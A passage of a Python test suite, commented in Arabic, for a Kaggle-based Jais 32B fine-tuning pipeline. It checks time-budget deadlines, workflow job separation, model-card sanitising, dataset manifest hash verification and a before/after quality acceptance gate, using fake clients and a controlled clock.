    ok = ok and d2 == 1060 + 100 * 60 and d2 < d
    # (3) الميزانية مستهلكة قبل المراقبة → صفر انتظار (الأرضية «الآن»):
    # بدء=1000 · الآن=25000 (تجاوز hard=19900) → الموعد = الآن نفسه
    d3 = mlib.monitor_deadline(1000, 25000, 340, 360, 30)
    ok = ok and d3 == 25000
    # (4) توافق خلفي: بدء الوظيفة مجهول → حد الإعداد وحده (استخدام يدوي)
    d4 = mlib.monitor_deadline(None, 1060, 330, 360, 30)
    ok = ok and d4 == 1060 + 330 * 60
    ok = ok and mlib.tail_remaining_seconds(None, d4, 360) is None
    # (5) فشل مغلق عند تناقض المقاييس (احتياطي ≥ ميزانية · أصفار · نواقص)
    for bad in ((30, 30), (0, 30), (360, 0), (-5, 30), (None, 5), (360, None)):
        try:
            mlib.validate_time_budget(*bad)
            ok = False
        except ValueError:
            pass
    try:
        mlib.monitor_deadline(1000, 1060, 340, 30, 30)
        ok = False  # احتياطي = ميزانية → لا مجال انتظار — يجب أن يُرفض
    except ValueError:
        pass
    # (6) حتمية (قرار قابل للتدقيق من السجل الخام — نفس المدخلات نفس المخرجات)
    ok = ok and mlib.monitor_deadline(1000, 1060, 340, 360, 30) == d
    check("M3C-T21 الموعد النهائي المُرتكز بداية الوظيفة: min(سقف الإعداد، "
          "بدء الوظيفة + الميزانية − احتياطي الذيل) بأرضية «الآن» — الحد المُرتكز "
          "يفوز عند تجاوز السقف · الذيل المضمون = الاحتياطي بالضبط · الميزانية "
          "المستهلكة = صفر انتظار · توافق خلفي بلا بدء وظيفة · تناقض المقاييس "
          "فشل مغلق · حتمية القرار", bool(ok))


def t22_coordinator_time_budget_modes():
    """M3C-T22 — أنماط المنسّق تحت الميزانية المُرتكزة: تكامل حقيقي لـmain()
    بعميل Kaggle وهمي وساعة متحكم بها وتحقق HF وهمي — بلا شبكة ولا أسرار.
    يثبت سلوكيًا الحالات الحدية التي كانت تفقد ذيل السير."""
    import shutil
    import tempfile
    import time as _time_mod
    import types
    import urllib.request
    import m3_canary_push_run as coord

    base = tempfile.mkdtemp(prefix="m3c-t22-")
    real_urlopen = urllib.request.urlopen
    real_time_fn, real_sleep = _time_mod.time, _time_mod.sleep
    argv_backup = sys.argv[:]
    mods_backup = {k: sys.modules.get(k) for k in
                   ("kaggle", "kaggle.api", "kaggle.api.kaggle_api_extended")}

    class _Resp:
        def __init__(self, payload):
            self._p = payload

        def read(self):
            return json.dumps(self._p).encode()

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    class _FakeApi:
        # status_seq فارغة = QUEUED دائمًا (نواة لا تكتمل أبدًا)
        def __init__(self, status_seq=()):
            self.status_seq = list(status_seq)
            self.polls = 0
            self.output_calls = 0
            self.push_calls = 0

        def authenticate(self):
            pass

        def quota_view(self):
            # (دفعة 42) حصة حقيقية الشكل: البوابة الحية الجديدة تقرؤها فعليًا
            # قبل أي دفع (total − used − reserved) — 30.0 متبقية تجتاز 8.75
            class _Dur:
                def __init__(self, hrs):
                    self._hrs = hrs

                def total_seconds(self):
                    return self._hrs * 3600

            class _Q:
                pass
            gpu = _Q()
            gpu.time_used = _Dur(0.0)
            gpu.time_reserved = _Dur(0.0)
            gpu.total_time_allowed = _Dur(30.0)
            tpu = _Q()
            tpu.time_used = _Dur(0.0)
            tpu.time_reserved = _Dur(0.0)
            tpu.total_time_allowed = _Dur(20.0)
            q = _Q()
            q.gpu_quota = gpu
            q.tpu_quota = tpu
            q.quota_refresh_time = "2026-12-26T00:00:00Z"
            return q

        def kernels_status(self, ref):
            self.polls += 1
            name = self.status_seq.pop(0) if self.status_seq else "QUEUED"
            class R:
                pass
            r = R()
            class _St:
                pass
            st = _St()
            st.name = name
            r.status = st
            r.failure_message = ""
            return r

        def kernels_output(self, ref, path=None, force=False):
            self.output_calls += 1
            return ([os.path.join(path, "m3-canary-jais32b.log")], None)

        def kernels_push(self, kdir):
            class P:
                version_number = 99
                url = "https://www.kaggle.com/code/testuser/m3-canary-jais32b"
                error = None
            self.push_calls += 1
            return P()

    def _run(coord, argv, status_seq, clock0):
        """ينفّذ main() بعميل كاجل وهمي وساعة تبدأ عند clock0 — بدء الوظيفة
        يأتي من وسيط --job-started-epoch في argv نفسه (كما في السير)."""
        fake = _FakeApi(status_seq)
        kag = types.ModuleType("kaggle")
        api_pkg = types.ModuleType("kaggle.api")
        ext = types.ModuleType("kaggle.api.kaggle_api_extended")
        ext.KaggleApi = lambda: fake
        kag.api = api_pkg
        api_pkg.kaggle_api_extended = ext
        sys.modules["kaggle"] = kag
        sys.modules["kaggle.api"] = api_pkg
        sys.modules["kaggle.api.kaggle_api_extended"] = ext
        clock = {"t": clock0}
        _time_mod.time = lambda: clock["t"]
        _time_mod.sleep = lambda s: clock.__setitem__("t", clock["t"] + s)
        urllib.request.urlopen = lambda req, timeout=60: _Resp(
            {"tags": ["license:apache-2.0"], "sha": "deadbeef", "gated": False})
        sys.argv = ["m3_canary_push_run.py"] + argv
        code = 0
        try:
            coord.main()
        except SystemExit as e:
            code = e.code if isinstance(e.code, int) else 1
        finally:
            sys.argv = argv_backup
            for k, v in mods_backup.items():
                if v is None:
                    sys.modules.pop(k, None)
                else:
                    sys.modules[k] = v
            urllib.request.urlopen = real_urlopen
            _time_mod.time, _time_mod.sleep = real_time_fn, real_sleep
        return code, fake, clock["t"]

    ok = True
    try:
        T0 = 1_700_000_000
        # (أ) مسار الجمع عند اكتمال النواة: ينزّل ويكتب الدليل ويخرج 0
        out_a = os.path.join(base, "a")
        code, fake, _ = _run(coord, ["--kaggle-user", "testuser", "--download-dir", out_a,
                                     "--collect-only", "--max-wait-minutes", "10",
                                     "--job-started-epoch", str(T0),
                                     "--budget-minutes", "360",
                                     "--tail-reserve-minutes", "30"],
                             ["QUEUED", "QUEUED", "COMPLETE"], T0)
        ev_a = os.path.join(out_a, "kaggle-run-evidence.json")
        ok = ok and code == 0 and fake.output_calls == 1 and os.path.isfile(ev_a)
        if os.path.isfile(ev_a):
            with open(ev_a, encoding="utf-8") as f:
                ev = json.load(f)
            ok = ok and ev.get("status") == "COMPLETE" and ev.get("collect_only") is True
        # (ب) المراقبة-فقط (وضع دفع كما في وظيفة monitor): لا تنزيل ولا دليل
        out_b = os.path.join(base, "b")
        code_b, fake_b, _ = _run(coord, ["--kaggle-user", "testuser", "--download-dir", out_b,
                                        "--monitor-only", "--max-wait-minutes", "10",
                                        "--job-started-epoch", str(T0),
                                        "--budget-minutes", "360",
                                        "--tail-reserve-minutes", "5"],
                                ["QUEUED", "QUEUED", "COMPLETE"], T0)
        ok = ok and code_b == 0 and fake_b.output_calls == 0 and fake_b.push_calls == 1 \
            and not os.path.isfile(os.path.join(out_b, "kaggle-run-evidence.json"))
        # (ج) السقف من بدء المراقبة (نواة لا تكتمل): خروج 2 بلا تنزيل
        out_c = os.path.join(base, "c")
        code_c, fake_c, end_c = _run(coord, ["--kaggle-user", "testuser", "--download-dir", out_c,
                                            "--collect-only", "--max-wait-minutes", "2",
                                            "--job-started-epoch", str(T0),
                                            "--budget-minutes", "360",
                                            "--tail-reserve-minutes", "30"],
                                    [], T0)
        ok = ok and code_c == 2 and fake_c.output_calls == 0 \
            and end_c - T0 <= 2 * 60 + 60  # خروج عند السقف (بأقصى دورة استطلاع واحدة زيادة)
        # (د) الحالة الحدية الجوهرية: 335د من الميزانية استُهلكت قبل المراقبة
        # (إعداد بطيء/طابور طويل ضمن نفس الوظيفة) → الموعد المُرتكز = الآن →
        # استطلاع واحد وصفر نوم وخروج 2 فورًا — النمط القديم (سقف من بدء
        # المراقبة) كان سينتظر 340د إضافية فوق الـ335 ويقتل الذيل كاملًا عند
        # حد المنصة 360د.
        out_d = os.path.join(base, "d")
        late = T0 + 335 * 60  # الوظيفة بدأت قبل 335 دقيقة
        code_d, fake_d, end_d = _run(coord, ["--kaggle-user", "testuser", "--download-dir", out_d,
                                            "--collect-only", "--max-wait-minutes", "340",
                                            "--job-started-epoch", str(T0),
                                            "--budget-minutes", "360",
                                            "--tail-reserve-minutes", "30"],
                                    [], late)
        ok = ok and code_d == 2 and fake_d.polls == 1 and fake_d.output_calls == 0 \
            and end_d == late  # صفر نوم: لم يمضِ أي وقت انتظار إضافي
        # (هـ) إعداد فاسد (احتياطي ≥ ميزانية): فشل مغلق قبل أي دفع أو مراقبة
        out_e = os.path.join(base, "e")
        code_e, fake_e, _ = _run(coord, ["--kaggle-user", "testuser", "--download-dir", out_e,
                                        "--collect-only", "--job-started-epoch", str(T0),
                                        "--budget-minutes", "30",
                                        "--tail-reserve-minutes", "30"],
                                ["COMPLETE"], T0)
        ok = ok and code_e == 1 and fake_e.polls == 0 and fake_e.push_calls == 0
    finally:
        shutil.rmtree(base, ignore_errors=True)
    check("M3C-T22 أنماط المنسّق تحت الميزانية المُرتكزة (عميل وهمي + ساعة "
          "متحكم بها): الجمع عند الاكتمال ينزّل ويوثّق ويخرج 0 · المراقبة-فقط "
          "لا تنزّل ولا توثّق (فصل الجمع) · السقف خروج 2 بلا تنزيل · الحالة "
          "الحدية (335د مستهلكة قبل المراقبة): استطلاع واحد وصفر نوم وخروج "
          "فوري — لا 340د إضافية تأكل الذيل · المقاييس المتناقضة فشل مغلق "
          "قبل أي دفع", bool(ok))


def t23_workflow_collect_separation():
    """M3C-T23 — بنية السير: فصل الجمع عن الانتظار ووسائط الارتكاز
    (فحص نصي مقصود بلا اعتماديات — نفس عرف الفحوص البنيوية القائمة)."""
    wf = read(WF)
    ok = True
    # (أ) لا مهلة فوق حد المنصة (كانت 375 — قيمة بلا أثر تخفي النية الكامنة)
    ok = ok and "timeout-minutes: 375" not in wf
    ok = ok and wf.count("timeout-minutes: 360") == 2
    # (ب) وظيفتان منفصلتان: مراقبة (بلا جمع) وجمع مستقلة بعد needs
    ok = ok and "\n  monitor:" in wf and "\n  collect:" in wf
    mon_part, col_part = wf.split("\n  collect:", 1)
    ok = ok and "needs: [monitor]" in col_part
    ok = ok and "if: ${{ always() && !cancelled() }}" in col_part
    ok = ok and "if: ${{ !inputs.collect_only }}" in mon_part
    # (ج) المراقبة لا تجمع؛ الجمع يجمع: الأعلام حصرًا في وظيفتها
    ok = ok and "--monitor-only" in mon_part and "--collect-only" not in mon_part
    ok = ok and "--collect-only" in col_part and "--monitor-only" not in col_part
    # (د) وسائط الارتكاز في الوظيفتين + احتياطي ذيل الجمع 30د (≥12× أسوأ ذيل مقيس)
    for part, reserve in ((mon_part, 5), (col_part, 30)):
        ok = ok and "--job-started-epoch" in part
        ok = ok and "--budget-minutes 360" in part
        ok = ok and f"--tail-reserve-minutes {reserve}" in part
        # تسجيل بدء الوظيفة أول خطوة صريحة (مرجع الارتكاز قبل أي إعداد)
        ok = ok and part.index("Record job start epoch") < part.index("Checkout")
    # (هـ) خطوات الذيل في وظيفة الجمع حصرًا — فصل بنيوي لا يُخترق
    for marker in ("Upload adapter + latest checkpoint", "m3_evidence_commit.py",
                   "Upload artifacts", "Outcome gate",
                   "m3-canary-jais32b-${{ github.run_number }}",
                   "ckpt-latest.json", "train-jais-3-32b-qlora-r8-v6"):
        ok = ok and marker in col_part
    ok = ok and "m3_evidence_commit.py" not in mon_part and "Outcome gate" not in mon_part
    check("M3C-T23 بنية السير (فصل الجمع عن الانتظار): وظيفتان لكل منهما "
          "timeout≤360 (لا 375) · الجمع needs+if:always&&!cancelled (تعمل حتى "
          "بعد قتل المنصة للمراقبة — القتل failure وفق التوثيق) · المراقبة "
          "تتخطى عند collect_only · وسائط الارتكاز وبدء الوظيفة أولًا في "
          "الوظيفتين · خطوات الذيل (HF/التزام/أرتيفاكت/بوابة) في الجمع حصرًا "
          "باحتياطي 30د", bool(ok))


def t24_upload_dirs_card_guard():
    """M3C-T24 — حرس بطاقة دليلي الرفع الموحّد (علّة التشغيل 47754398100):
    سلوكي على mlib.sanitize_dir_model_card (كلا شكلي base_model الفاسد +
    السليمة أصلًا بلا مساس + لا README يمضي + بلا حقل فشل مغلق) وساكن على
    السير: الحرس على دليل المحول قبل الرفع الأول وعلى دليل نقطة التحقق
    بعد فحص trainer_state وقبل رفعها مباشرة (السطر 47 الفاشل سابقًا)."""
    import tempfile
    import m3_canary_lib as mlib

    def w(d, txt):
        with open(os.path.join(d, "README.md"), "w", encoding="utf-8") as f:
            f.write(txt)

    def r(d):
        with open(os.path.join(d, "README.md"), encoding="utf-8") as f:
            return f.read()

    RID = "inception42/Jais-3-32B"
    ok = True
    # (1) سطر واحد فاسد — شكل بطاقة PEFT الذاتية
    with tempfile.TemporaryDirectory() as d:
        w(d, "---\nbase_model: /tmp/jais32b-local\nlibrary_name: peft\n---\n")
        v, did = mlib.sanitize_dir_model_card(d, RID)
        ok = ok and did and v == RID and mlib.adapter_card_base_model(r(d)) == RID
    # (2) كتلة قائمة فاسدة — الشكل المرصود فعليًا في خطأ التشغيل
    #     47754398100 («base_model.0» with value /tmp/jais32b-local)
    with tempfile.TemporaryDirectory() as d:
        w(d, "---\nbase_model:\n- /tmp/jais32b-local\nlibrary_name: peft\n---\n")
        v, did = mlib.sanitize_dir_model_card(d, RID)
        body = r(d)
        ok = ok and did and v == RID \
            and mlib.adapter_card_base_model(body) == RID and "/tmp" not in body
    # (3) سليمة أصلًا: بلا كتابة وبلا تغيير بايت واحد
    good = "---\nbase_model: " + RID + "\nlibrary_name: peft\n---\n"
    with tempfile.TemporaryDirectory() as d:
        w(d, good)
        v, did = mlib.sanitize_dir_model_card(d, RID)
        ok = ok and (not did) and v == RID and r(d) == good
    # (4) لا README: الرفع يمضي (البطاقة اختيارية)
    with tempfile.TemporaryDirectory() as d:
        v, did = mlib.sanitize_dir_model_card(d, RID)
        ok = ok and v is None and did is False
    # (5) بلا حقل base_model: فشل مغلق (لا اختلاق حقل — نفس عقد دفعة 28)
    with tempfile.TemporaryDirectory() as d:
        w(d, "---\nlibrary_name: peft\n---\n")
        raised = False
        try:
            mlib.sanitize_dir_model_card(d, RID)
        except ValueError:
            raised = True
        ok = ok and raised
    # (6) ساكن على السير: الحرس على الدليلين في مواضعهما الصحيحة —
    #     دليل المحول قبل الرفع الأول، ودليل النقطة بعد فحص trainer_state
    #     وقبل رفعها مباشرة، وتعريف واحد ونداءان حصرًا
    wf = read(WF)
    i_ad = wf.find("guard_card(adapter_dir)")
    i_tok = wf.find("token = os.environ[\"HF_TOKEN\"]")
    i_up1 = wf.find("folder_path=adapter_dir")
    i_ptr = wf.find('os.path.join(ckpt_dir, "trainer_state.json")')
    i_ck = wf.find("guard_card(ckpt_dir)")
    i_up2 = wf.find("folder_path=ckpt_dir")
    ok = ok and 0 < i_ad < i_tok < i_up1 \
        and 0 < i_ptr < i_ck < i_up2 \
        and "def guard_card(dirpath):" in wf \
        and wf.count("guard_card(adapter_dir)") == 1 \
        and wf.count("guard_card(ckpt_dir)") == 1
    check("M3C-T24 حرس بطاقة دليلي الرفع الموحّد (علّة 47754398100): كتلة "
          "القائمة المرصودة والسطر الواحد يُصححان ويُتحقق من الملف بعد "
          "الكتابة · السليمة بلا مساس · لا README يمضي · بلا حقل فشل مغلق "
          "ValueError · السير: الحرس على دليلي المحول ونقطة التحقق في "
          "مواضعهما قبل كل رفع", bool(ok))


def t25_therapeutic_session_readiness():
    """M3C-T25 — (دفعة 36) جاهزية الجلسة العلاجية القابلة للتحقق قبل أي GPU:
    (1) بصمات مزيج v0.2 تتحقق فعليًا من MANIFEST (فاشل-مغلق عند أي تلاعب بعد
    الاعتماد) · (2) العينة الحرجة المجمّدة مربوطة بالبطارية بصمة-بصمة ومعرفاتها
    العشرون هي ما تقيسه النواة (لا قائمة يدوية) · (3) أصل OOD مستقل بمعرفات
    ood-selfcheck-only بلا أي تداخل مع البطارية/المجسات/الدخان (قانون عزل
    الأصول) ودمجه لا يمس الأصلين المجمدين · (4) حارس الأساس النظيف في النواة
    يرفض أي مصدر استئناف قبل بدء التدريب (THERAPEUTIC_CLEAN_BASE) · (5) مقاييس
    حيوية التفكير تحسب truncated_n والإغلاق الفوري ووسيط طول الخام · (6) لا
    دليل جلسة علاجية مختلق في المستودع قبل التشغيل الفعلي (لا اختلاق)."""
    import tempfile
    import shutil
    import m3_canary_lib as mlib
    ok = True
    k = read(KERNEL)
    # (دفعة 51) مزيج النواة المسلح للجولة 6 هو v0.6-grounded — بصماته تتحقق
    # فعليًا بنفس بوابة النواة (والتلاعب يُكشف في الشكلين).
    rep05 = mlib.verify_dataset_manifest(
        os.path.join(ROOT, "datasets", "v0.6-grounded", "MANIFEST.json"))
    ok = ok and rep05.get("ok") is True and rep05.get("dataset") == "v0.6-grounded"
    # (1) بصمات MANIFEST — تحقق فعلي من ملفات v0.4-grounded (مزيج الجولة 5)
    #     بعد تفعيله بدفعة 49) وv0.3 وv0.2 (المزيجان المعتمدان سابقًا — محفوظان لا يُمسان)
    import shutil
    rep = mlib.verify_dataset_manifest(
        os.path.join(ROOT, "datasets", "v0.3", "MANIFEST.json"))
    ok = ok and rep["ok"] and rep["checked"] >= 18
    rep02 = mlib.verify_dataset_manifest(
        os.path.join(ROOT, "datasets", "v0.2", "MANIFEST.json"))
    ok = ok and rep02["ok"] and rep02["checked"] >= 10
    # (دفعة 49 — تفعيل v0.4-grounded) مزيج النواة الحالي يتحقق فعليًا ببوابة
    # النواة نفسها (mlib.verify_dataset_manifest الموسعة لدعم الشكل المتداخل
    # files — لا مسار خاص: المصدر الواحد للحقيقة) والمزيجان السابقان محفوظان.
    rep04 = mlib.verify_dataset_manifest(
        os.path.join(ROOT, "datasets", "v0.4-grounded", "MANIFEST.json"))
    ok = ok and rep04["ok"] and rep04["checked"] >= 4 \
        and rep04.get("dataset") == "v0.4-grounded"
    # النواة توجه إلى v0.6-grounded (دفعة 51 — تجهيز الجولة 6 بأمر المالك:
    # علاج جذور فشل الجولة 5 في بنية البيانات) ومزيجا الجولة 5 وv0.3 محفوظان
    ok = ok and 'DATASET_VERSION = "v0.6-grounded"' in k \
        and 'DATASET_VERSION = "v0.4-grounded"' not in k \
        and 'DATASET_VERSION = "v0.3"' not in k
    # فشل-مغلق: بصمة معدلة تُكشف (محاكاة تلاعب بعد الاعتماد) — الشكل المسطّح (v0.3)
    with tempfile.TemporaryDirectory() as d:
        tampered = os.path.join(d, "MANIFEST.json")
        m = json.load(open(os.path.join(ROOT, "datasets", "v0.3", "MANIFEST.json"),
                           encoding="utf-8"))
        first = sorted(m["files_sha256"])[0]
        m["files_sha256"][first] = "0" * 64
        json.dump(m, open(tampered, "w", encoding="utf-8"))
        bad = mlib.verify_dataset_manifest(tampered)
        # الملف المعدل نفسه يحمل البصمة المزورة فلا يطابق الموجود تحتها
        ok = ok and (not bad["ok"])
    # فشل-مغلق: بصمة معدلة تُكشف في الشكل المتداخل (v0.4-grounded — دفعة 49)
    # مع نسخ ملفات البيانات الفعلية فيتحقق mismatched لا missing
    with tempfile.TemporaryDirectory() as d:
        for f in sorted(os.listdir(os.path.join(ROOT, "datasets", "v0.4-grounded"))):
            if f.endswith(".jsonl"):
                shutil.copyfile(os.path.join(ROOT, "datasets", "v0.4-grounded", f),
                                os.path.join(d, f))
        tampered = os.path.join(d, "MANIFEST.json")
        m = json.load(open(os.path.join(ROOT, "datasets", "v0.4-grounded",
                                        "MANIFEST.json"), encoding="utf-8"))
        first = sorted(m["files"])[0]
        m["files"][first]["sha256"] = "0" * 64
        json.dump(m, open(tampered, "w", encoding="utf-8"))
        bad = mlib.verify_dataset_manifest(tampered)
        ok = ok and (not bad["ok"]) and first in bad.get("mismatched", [])
        # وإدخال متداخل تالف بلا بصمة = رفض مغلق (malformed لا تجاهل)
        m["files"][first] = {"n": m["files"][first].get("n")}
        json.dump(m, open(tampered, "w", encoding="utf-8"))
        bad2 = mlib.verify_dataset_manifest(tampered)
        ok = ok and (not bad2["ok"]) and first in bad2.get("malformed", [])
    # (2) العينة الحرجة المجمّدة — الربط بالبطارية + مطابقة ما تستخدمه النواة
    ids, binding = mlib.frozen_critical_ids(
        os.path.join(ROOT, "evaluation", "critical-sample-v1.json"),
        os.path.join(ROOT, "evaluation", "alkemos-eval-v0.jsonl"))
    ok = ok and len(ids) == 20 and binding["battery_binding_ok"] \
        and "frozen_eval_case_ids()" in k \
        and 'CRITICAL_SAMPLE_REL = "evaluation/critical-sample-v1.json"' in k
    # فشل-مغلق: فك الربط يُرفض (بصمة بطارية مغايرة)
    with tempfile.TemporaryDirectory() as d:
        cs = os.path.join(d, "critical.json")
        sample = json.load(open(os.path.join(ROOT, "evaluation",
                                             "critical-sample-v1.json"),
                                encoding="utf-8"))
        sample["battery_sha256"] = "f" * 64
        json.dump(sample, open(cs, "w", encoding="utf-8"))
        raised = False
        try:
            mlib.frozen_critical_ids(cs, os.path.join(
                ROOT, "evaluation", "alkemos-eval-v0.jsonl"))
        except ValueError:
            raised = True
        ok = ok and raised
    # (3) أصل OOD مستقل ومعزول — صفر تداخل معرفات مع البطارية/المجسات/الدخان
    def _ids(path):
        return {json.loads(l)["id"] for l in open(path, encoding="utf-8") if l.strip()}
    ood_path = os.path.join(ROOT, "evaluation", "m2", "m2-ood-selfcheck-v1.jsonl")
    ok = ok and os.path.isfile(ood_path)
    if ok:
        ood = [json.loads(l) for l in open(ood_path, encoding="utf-8") if l.strip()]
        battery_ids = _ids(os.path.join(ROOT, "evaluation", "alkemos-eval-v0.jsonl"))
        probe_ids = _ids(os.path.join(
            ROOT, "evaluation", "m2", "m2-trainer-probes-v1.3.jsonl"))
        smoke_ids = _ids(os.path.join(
            ROOT, "evaluation", "m2", "m2-speed-smoke-v1.jsonl"))
        ood_ids = {r["id"] for r in ood}
        ok = ok and len(ood) == 2 \
            and all(r.get("purpose") == "ood-selfcheck-only" for r in ood) \
            and all("auto_check" not in r for r in ood) \
            and not (ood_ids & battery_ids) and not (ood_ids & probe_ids) \
            and not (ood_ids & smoke_ids) \
            and set(mlib.OOD_PROBE_IDS) == ood_ids
        # الدمج لا يمس الأصلين المجمدين ويوثق بصمتيهما
        with tempfile.TemporaryDirectory() as d:
            merged = os.path.join(d, "merged.jsonl")
            mrep = mlib.merge_probes_files(
                os.path.join(ROOT, "evaluation", "m2", "m2-trainer-probes-v1.3.jsonl"),
                ood_path, merged)
            ok = ok and mrep["n_base"] == 14 and mrep["n_ood"] == 2 \
                and mrep["n_merged"] == 16 and len(mrep["base_probes_sha256"]) == 64 \
                and len(mrep["ood_probes_sha256"]) == 64
    # (4) حارس الأساس النظيف في النواة — يسبق اكتشاف الاستئناف ويرفض كل المصادر
    i_guard = k.find("if THERAPEUTIC_CLEAN_BASE:")
    i_find = k.find("resume_dir, resume_source = find_resume_ckpt()")
    ok = ok and 0 < i_guard < i_find and "THERAPEUTIC_CLEAN_BASE = True" in k \
        and "لا تستأنف المحول القديم" in k
    # (5) مقاييس حيوية التفكير — سلوكية (فاشل-مغلق في المعنى لا أرقام مختلقة)
    rows = [
        {"finish_reason": "length", "think_leak": True,
         "raw": "<ifm|think>\n</ifm|think>جواب", "raw_len": 30},
        {"finish_reason": "stop", "think_leak": False,
         "raw": "The user wants to calculate", "raw_len": 3400},
        {"finish_reason": "stop", "think_leak": True,
         "raw": "<ifm|think_fast>x=1</ifm|think_fast>ok", "raw_len": 100},
    ]
    live = mlib.think_liveness_summary(rows)
    ok = ok and live["n"] == 3 and live["truncated_n"] == 1 \
        and live["think_tagged_n"] == 2 and live["immediate_closure_n"] == 1 \
        and live["median_raw_len"] == 100
    ok = ok and "think_liveness_summary" in k and "ood_selfcheck" in k \
        and "truncated_n" in k
    # (6) لا دليل جلسة علاجية مختلق قبل التشغيل الفعلي (لا اختلاق)
    therapeutic_ev = os.path.join(
        RES_M3, "train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json")
    # (دفعة 38 — تحديث الحارس بعد التشغيل الفعلي وفق عرف المستودع بلا خفض المعيار):
    # كان الفحص يرفض وجود أي دليل علاجي قبل التشغيل («لا اختلاق») — والجلسة نُفّذت
    # واكتملت بالنواة COMPLETE والتزم السير أدلتها الحقيقية (الالتزام 0a24927)،
    # فيصير الحارس الآن: الدليل موجود ⇐ يجب أن يكون نتاج تشغيل حقيقي وحده:
    # حكم training_pass مفردًا (لا ازدواج overall_pass في رأس الدليل) بقيمة
    # فعلية True وبلا رسالة فشل — أي غياب أو تلفيف يعاد الفحل.
    ok = ok and os.path.exists(therapeutic_ev)
    if os.path.exists(therapeutic_ev):
        try:
            with open(therapeutic_ev, encoding="utf-8") as f:
                _ev = json.load(f)
            ok = ok and "training_pass" in _ev and "overall_pass" not in _ev \
                and _ev.get("training_pass") is True and _ev.get("failure") is None
        except Exception:
            ok = False
    # السير رُفع لمسار أوزان الجولة 5 الجديد (لا يطابق مسارات الجولات السابقة)
    # (دفعة 49) مسارات الجولة 4 (v4) لا تُعاد — أسماء الجولة 5 مستقلة
    wf = read(WF)
    ok = ok and 'train-jais-3-32b-qlora-r8-v6' in wf \
        and 'adapter-r8-v6' in wf \
        and 'base_path = "train-jais-3-32b-qlora-r8-v6"' in wf \
        and '--evidence-json train-jais-32b-qlora-r8-t4x2-v6.json' in wf \
        and '--training-log train-jais-32b-r8-v6-training-log.jsonl' in wf \
        and 'base_path = "train-jais-3-32b-qlora-r8-v2-therapeutic"' not in wf \
        and 'train-jais-3-32b-qlora-r8-v3' not in wf \
        and 'adapter-r8-v3' not in wf \
        and 'base_path = "train-jais-3-32b-qlora-r8-v4"' not in wf \
        and 'ADAPTER_DIR="/tmp/kernel-out/canary-out/adapter-r8-v4"' not in wf \
        and '--evidence-json train-jais-32b-qlora-r8-t4x2-v4.json' not in wf \
        and 'base_path = "train-jais-3-32b-qlora-r8-v5"' not in wf \
        and 'ADAPTER_DIR="/tmp/kernel-out/canary-out/adapter-r8-v5"' not in wf \
        and '--evidence-json train-jais-32b-qlora-r8-t4x2-v5.json' not in wf
    check("M3C-T25 جاهزية جولة التدريب 6 قبل أي GPU (دفعة 51): بصمات v0.6-grounded (مزيج النواة المُجهز) وv0.4-grounded (مزيج الجولة 5) وv0.3 وv0.2 (المعتمدون سابقًا) تتحقق فعليًا من MANIFEST ببوابة النواة نفسها (والتلاعب يُكشف في الشكلين المسطّح والمتداخل — mismatched وmalformed بلا تجاهل) · العينة الحرجة المجمّدة 20 مربوطة بالبطارية وهي مصدر قياس النواة (وفك الربط يُرفض) · أصل OOD معزول بمعرفات ood-selfcheck-only (صفر تداخل + دمج موثق البصمات) · حارس الأساس النظيف يرفض أي مصدر استئناف قبل التدريب · مقاييس حيوية التفكير سلوكية · الدليل العلاجي بعد التشغيل الفعلي (دفعة 38) موجودًا بحكم training_pass مفردًا True وبلا فشل — وأي غياب أو تلفيف يُفشل الفحص · السير بمسارات أوزان الجولة 6 الجديدة (v6 — لا مساس بمسارات الجولات السابقة)", bool(ok))




def t26_quality_acceptance_gate():
    """M3C-T26 — (دفعة 42) بوابة قبول جودة الجولة (أمر المالك في مراجعة الجاهزية):
    بوابات مفصولة لا توازن من مقارنة قبل/بعد — (1) صفر تراجع رقمي يجوز،
    والتراجع الفعلي يُرفض بابه؛ (2) تراجع الحكم/السلامة/اللغة يُرفض كلٌّ بابه؛
    (3) البتر البعدي أو غياب الإجابة يُرفض؛ (4) القياس البعدي الغائب (مؤجل)
    = None = لا قبول بلا قياس (فشل مغلق)؛ (5) النواة توظف البوابة وتوثقها
    وتربط حكمها الأعلى round_acceptance = training_pass AND quality_pass
    وترفض صراحة عند فشل الجودة (رسالة رفض بلا خفض معيار)."""
    import m3_canary_lib as mlib
    k = read(KERNEL)
    ok = True
    # (1) لا تراجع رقمي → القبول جائز (حالة مرجعية سليمة)
    good = {
        "EVAL-v0-001": {"num_score_before": 0.583, "num_score_after": 0.583,
                        "verdict_before": None, "verdict_after": None,
                        "safety_before": True, "safety_after": True,
                        "lang_match_before": True, "lang_match_after": True,
                        "truncated_after": False, "empty_after": False},
        "M2P-01": {"num_score_before": 1.0, "num_score_after": 1.0,
                   "verdict_before": None, "verdict_after": None,
                   "safety_before": None, "safety_after": None,
                   "lang_match_before": True, "lang_match_after": True,
                   "truncated_after": False, "empty_after": False},
    }
    g = mlib.quality_acceptance(good)
    ok = ok and g is not None and g["round_quality_pass"] is True \
        and all(g["gates"].values())
    # (2) كل باب تراجع يُرفض وحده (لا توازن بين الأبواب)
    def _mut(base, **kw):
        row = dict(base["EVAL-v0-001"]); row.update(kw)
        return {"EVAL-v0-001": row, "M2P-01": base["M2P-01"]}
    cases = [
        ("num_regression", _mut(good, num_score_after=0.25)),
        ("num_lost", _mut(good, num_score_after=None)),
        ("verdict_regression", _mut(good, verdict_before=True, verdict_after=False)),
        ("safety_regression", _mut(good, safety_after=False)),
        ("lang_regression", _mut(good, lang_match_after=False)),
        ("truncated_after", _mut(good, truncated_after=True)),
        ("empty_after", _mut(good, empty_after=True)),
    ]
    expected_failed_gate = {
        "num_regression": "Q1_num_no_regression", "num_lost": "Q1_num_no_regression",
        "verdict_regression": "Q2_verdict_no_regression",
        "safety_regression": "Q3_safety_no_regression",
        "lang_regression": "Q4_lang_no_regression",
        "truncated_after": "Q5_zero_truncated_after",
        "empty_after": "Q6_no_empty_answers_after",
    }
    for name, comp in cases:
        gg = mlib.quality_acceptance(comp)
        passed = bool(gg is not None and gg["round_quality_pass"] is False)
        if gg is not None:
            failed_gates = [gate for gate, value in gg["gates"].items() if value is False]
            # الباب المطلوب وحده هو الذي يرفض؛ تعطيل Q1 أو السماح بالبتر
            # في Q5 لا يُخفى خلف فشل بوابة أخرى.
            passed = passed and failed_gates == [expected_failed_gate[name]]
        if not passed:
            print(f"  طفرة {name} لم ترفضها البوابة المتخصصة")
        ok = ok and passed
    # (3) القياس البعدي الغائب = None (لا قبول بلا قياس — فشل مغلق)
